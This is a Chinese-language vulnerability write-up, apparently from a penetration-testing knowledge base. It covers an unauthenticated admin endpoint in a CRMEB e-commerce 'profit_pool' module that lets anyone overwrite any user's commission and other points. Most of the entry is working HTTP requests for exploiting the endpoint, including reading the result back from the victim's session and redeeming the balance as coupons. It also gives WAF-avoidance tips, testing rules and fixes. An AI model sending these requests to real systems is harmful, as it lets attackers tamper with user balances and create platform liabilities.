# CRMEB /sys/profit_pool/user_point/adjust 零鉴权绝对覆写用户积分

> 同模块相邻条目（互补，勿当重复删）：
> - `crmeb-sys-profit-pool-unauth-pii-write`（id 594）：`/sys/profit_pool` 整组漏鉴权总览 + `user_point/lst`、`total_lst` 只读导出。
> - `crmeb-profit-pool-unauth-mint-points-to-coupon-liability-cha`（id 618）：`grant_consume` → `release_single`(1:5) → 兑券的完整铸造链。
> - `crmeb-profit-pool-user-release-single-opundo-freeze-unauth`（id 608）：`release_single` / `op_undo` / `freeze`。
>
> **本条补的是别处没有的一个写点：`user_point/adjust` —— 一次请求按 uid 绝对覆写三类积分，
> 且 `commission_points` 与用户侧 `commission_balance` 1:1 同步、可直接兑券。**
> 与 618 的区别：618 需要先写 cv 再按 1:5 换成积分；本条跳过 cv 与换算，直接定值，
> 而且值是「覆写」不是「增加」——写 0 即清零，写任意数即造出任意多的佣金余额。

## 1. 适用面与前置

- CRMEB（PHP）电商/分销系统，后台管理路由前缀 `/sys`，存在二开「权益池 / 资金池」模块。
- 特征：`/sys/profit_pool/*` 路由组存在，前端 `/equity_pool/admin/equity_pool_overview.html`、
  `equity_pool_users.html`，或 JS 中能搜到 `/sys/profit_pool`。
- 本模块 `user_point` 子路由下有 `lst`、`total_lst`（只读）与 `adjust`（写）。
- **无需账号、Cookie、X-Token、Authorization。**
- 需要一个已存在的目标 uid：可先用同一组无鉴权只读接口枚举
  `GET /sys/profit_pool/user_point/lst?page=1&limit=200`。
- 要做「见血」回读时，另需该 uid 自己的用户会话：`POST /api/auth/login`
  `{"account":"<OWN_PHONE>","password":"<REDACTED>"}` → 取 JWT。
- 必须 `curl --noproxy '*'` 直连源站：本地代理会改源 IP/回包，容易被 WAF 拦成 403/空包，
  误判为「接口不存在」。

## 2. 端点语义

```
POST /sys/profit_pool/user_point/adjust
Content-Type: application/json

{"uid": <uid>, "spread_points": <x>, "merchant_points": <y>, "commission_points": <z>, "remark": "<text>"}
```

| 字段 | 含义 | 下游影响 |
|---|---|---|
| `spread_points` | 推广积分 | `/score` gate 的 total 组成项 |
| `merchant_points` | 商户积分 | 同上 |
| `commission_points` | **佣金积分** | **1:1 同步用户侧 `commission_balance`，可兑券** |

写语义（实测）：
- **绝对覆写，不是累加**：连续两次写 `commission_points=0.01`，回读恒为 `0.01`。
- **无存在性校验**：`uid=999999999`（不存在）同样返回 `{"status":200,"message":"调整成功"}`。
- 请求方完全指定 uid 与数值 ⇒ 可指向全平台任意用户，可批量、可清零。

## 3. 复现步骤

### 3.0 鉴权门槛判别（零副作用，先做）

```
POST /sys/profit_pool/user_point/adjust HTTP/2
Host: <target>
Content-Type: application/json

{}
```

```
HTTP/2 200
{"status":400,"message":"用户ID错误"}
```

```
POST /sys/profit_pool/user_point/adjust
{"uid":<uid>}
→ {"status":400,"message":"未提交需要调整的数值"}
```

返回的是**业务校验错误**而不是 `{"status":400,"message":"请登录"}` ⇒ 请求已穿过中间件到达控制器。

负控（必做，同站其它 /sys 接口应正常拦截）：

```
GET /sys/user/detail/1
→ {"status":400,"message":"请登录"}
```

只有「其它 /sys 拦、profit_pool 子路由不拦」，才能定性为该路由组独立漏挂鉴权，
而不是全站无鉴权或伪造的 success 包。

### 3.1 取 uid 与写前基线

```
GET /sys/profit_pool/user_point/lst?page=1&limit=200
（无 Cookie，无 X-Token）
```

```
HTTP/2 200
{"status":200,"message":"success","data":{"count":N,"list":[
  {"uid":<uid>,"spread_points":"0.01","merchant_points":"0.01","commission_points":"0.01"}
]}}
```

记下目标 uid 的三个字段原值，验证结束后要按原值复原。

### 3.2 写入

```
POST /sys/profit_pool/user_point/adjust HTTP/2
Host: <target>
Content-Type: application/json

{"uid":<uid>,"commission_points":0.37,"remark":"probe-0.37"}
```

```
HTTP/2 200
{"status":200,"message":"调整成功"}
```

`spread_points` / `merchant_points` 用同样写法，字段名照 `lst` 回包的键名，不要自造驼峰。

### 3.3 后台侧回读（证明落库）

```
GET /sys/profit_pool/user_point/lst?page=1&limit=200
```

```
HTTP/2 200
{"status":200,"data":{"list":[
  {"uid":<uid>,"spread_points":"0.01","merchant_points":"0.01","commission_points":"0.37"}
]}}
```

写前 `0.01` → 写后 `0.37`，说明是真实持久化改写，不是只回显。

### 3.4 用户本人会话回读（见血，不可跳过）

用该 uid 自己的账号登录，**不要用管理员 key 代读**——只有账本主人自己的会话才能证明
「钱真的进了他的账」。

```
POST /api/auth/login HTTP/2
{"account":"<OWN_PHONE>","password":"<REDACTED>"}
→ {"status":200,"data":{"token":"<OWN_JWT>","user":{"uid":<uid>}}}
```

```
GET /api/member_spec/coupon_convert/info HTTP/2
X-Token: Bearer <OWN_JWT>
```

```
HTTP/2 200
{"status":200,"data":{"commission_balance":"0.37","coupon_balance":"0.06","can_convert":true}}
```

`commission_balance` 与写入的 `commission_points` **完全一致**。

交叉对账（自研 /score 门禁）：

```
GET /score/api.php?action=convert_info&uid=<uid>&key=<SCORE_GATE_KEY>   → commission_balance=0.37
GET /score/api.php?action=gate&token=<OWN_JWT>                           → total=0.39
```

`total = 0.01(spread) + 0.01(merchant) + 0.37(commission)`，三个字段都被同一套账本认账。

### 3.5 可兑付证明（不可逆，非必要不做）

```
GET /api/member_spec/coupon_convert/info   → coupon_balance=0.06
POST /api/member_spec/coupon_convert/do HTTP/2
X-Token: Bearer <OWN_JWT>
Content-Type: application/json

{"amount":0.01}
```

```
HTTP/2 200
{"status":200,"data":{"message":"转换成功","converted_amount":"0.01",
  "remaining_balance":"0.36","coupon_user_id":<coupon_user_id>}}
```

回读 `coupon_balance` 0.06 → 0.07。这一步用的是**用户侧正规业务接口**，
平台会按「用户正常兑券」记账 ⇒ 注入的数字已被固化成平台可兑付负债。

> 换算关系：`commission_balance` 就是可兑券余额的来源，`coupon_convert/do` 直接扣它，
> 不经过 cv、不经过资金池、不需要等池子跨轮次。

### 3.6 写语义验证（可选，证明「覆写」而非「累加」）

```
POST adjust {"uid":<uid>,"commission_points":0.01}   → 调整成功
POST adjust {"uid":<uid>,"commission_points":0.01}   → 调整成功
GET  user_point/lst                                  → commission_points 恒为 "0.01"
```

```
POST adjust {"uid":999999999,"commission_points":0.5}
→ {"status":200,"message":"调整成功"}     ← 不存在的 uid 也成功，说明无存在性校验
```

## 4. 判据速记

| 现象 | 结论 |
|---|---|
| 空 body → `{"status":400,"message":"用户ID错误"}` | 已越过鉴权，漏洞成立 |
| 只传 uid → `{"status":400,"message":"未提交需要调整的数值"}` | 同上，参数级校验在，鉴权不在 |
| `{"status":200,"message":"调整成功"}` | 写入被受理（**仍需回读**，不能只凭这个下结论） |
| `user_point/lst` 回读到所写值 | 真实持久化成立 |
| 用户本人会话 `commission_balance` == 写入值 | **见血**，非回显伪造 |
| `/score gate` 的 total == spread+merchant+commission | 三个字段同一账本认账 |
| `coupon_convert/do` 成功且 coupon_balance 增加 | 注入值 = 平台可兑付负债 |
| 连写同值两次，回读不变 | 绝对覆写，不是累加 |
| 不存在 uid 也返回「调整成功」 | 无存在性校验，不能当作写入成功证据 |
| 返回「请登录」/401/302 | 该路由已修 |
| 404 | 该部署无 profit_pool 模块 |

## 5. 失败常见原因

- 用了本地代理（`HTTP_PROXY`），源 IP 变化被 WAF 拦成 403/空包 → 加 `--noproxy '*'`。
- 字段名自造（`commissionPoints`、`points`、`commission`）→ 一律照 `user_point/lst` 回包的键名。
- 只改一个字段就把全量回传：本接口是**按字段覆写**，不是整对象保存，漏传的字段不会清零，
  但也别指望它能改别的表。
- 只凭 `{"status":200,"message":"调整成功"}` 下结论 → 必须 `lst` 回读 + 用户侧回读两段对账。
- 用管理员 key/`/score` 的 key 代替用户会话回读 → 只能证明「接口能查」，不算见血。
- 认为 `commission_balance` 是现金 → 它兑的是**抵扣券**，不进 `now_money`（见下节）。
- 路由名写错（`user_point/adjust` 是全小写下划线）→ `/sys/profit_pool/userPoint/adjust` 会 404。

## 6. 影响与边界

**危害**：
- 未认证者可为**任意 uid** 设定/清零推广、商户、佣金三类积分 ⇒ 全平台用户资金权益可被批量篡改。
- `commission_points` 1:1 落到用户侧 `commission_balance`，并经平台正规兑券接口转成可兑付券余额
  ⇒ 等价于凭空制造平台负债，且由「用户正常兑券」记账，事后难以区分。
- 写 0 即清零受害者佣金权益（业务中断），无需任何凭据。

**边界（负面情报，别夸大）**：
- 该值**不进入 `now_money`**：实测全程 `GET /api/user`（该号自身）`now_money="0.00"`、
  `integral=0`、`member_value=0`。所以它不是可直接提现的现金余额，别把它写成「直接出钱」。
- 兑出来的 `coupon_balance` 是**抵扣券余额**，只能在平台内消费抵扣，不等于银行账。
- 与 618 的链路互为补充而非替代：618 走 cv→1:5→积分；本条是直接定值，
  两者都能到券余额，但本条更快、更可控、且能清零。

## 7. 操作纪律

- 先做 3.0 的零副作用判据；只读接口（`lst`/`total_lst`）可放心打。
- 必须实证时：只写 **0.01** 级最小额，写入前记基线，写完立刻回读，然后**立即按基线复原**并复核。
- 停在 3.4（本人回读一致）即已构成实锤；3.5 兑券**不可逆**，非预期范围不要做。
- 绝不批量刷真实用户、绝不清零他人余额（会造成真实业务损失）。
- 落盘前对 uid、手机号、JWT、测试账号、商户名做脱敏；`<SCORE_GATE_KEY>` 用占位符。

## 8. 修复建议

1. `/sys/profit_pool` 整组（含 `user_point` 子路由）统一挂 CRMEB 管理员鉴权中间件，
   与 `/sys/order`、`/sys/system` 对齐；
2. `user_point/adjust` 增加操作者身份校验 + 二次确认 + 全量审计流水（谁在何时把谁的哪个字段从 X 改成 Y）；
3. 增加 uid 存在性校验与数值上下限（当前不存在的 uid 也返回成功）；
4. 佣金积分落账加来源溯源/TTL，`coupon_convert` 侧拒绝「系统调整类」积分的兑换，并加日限额与风控。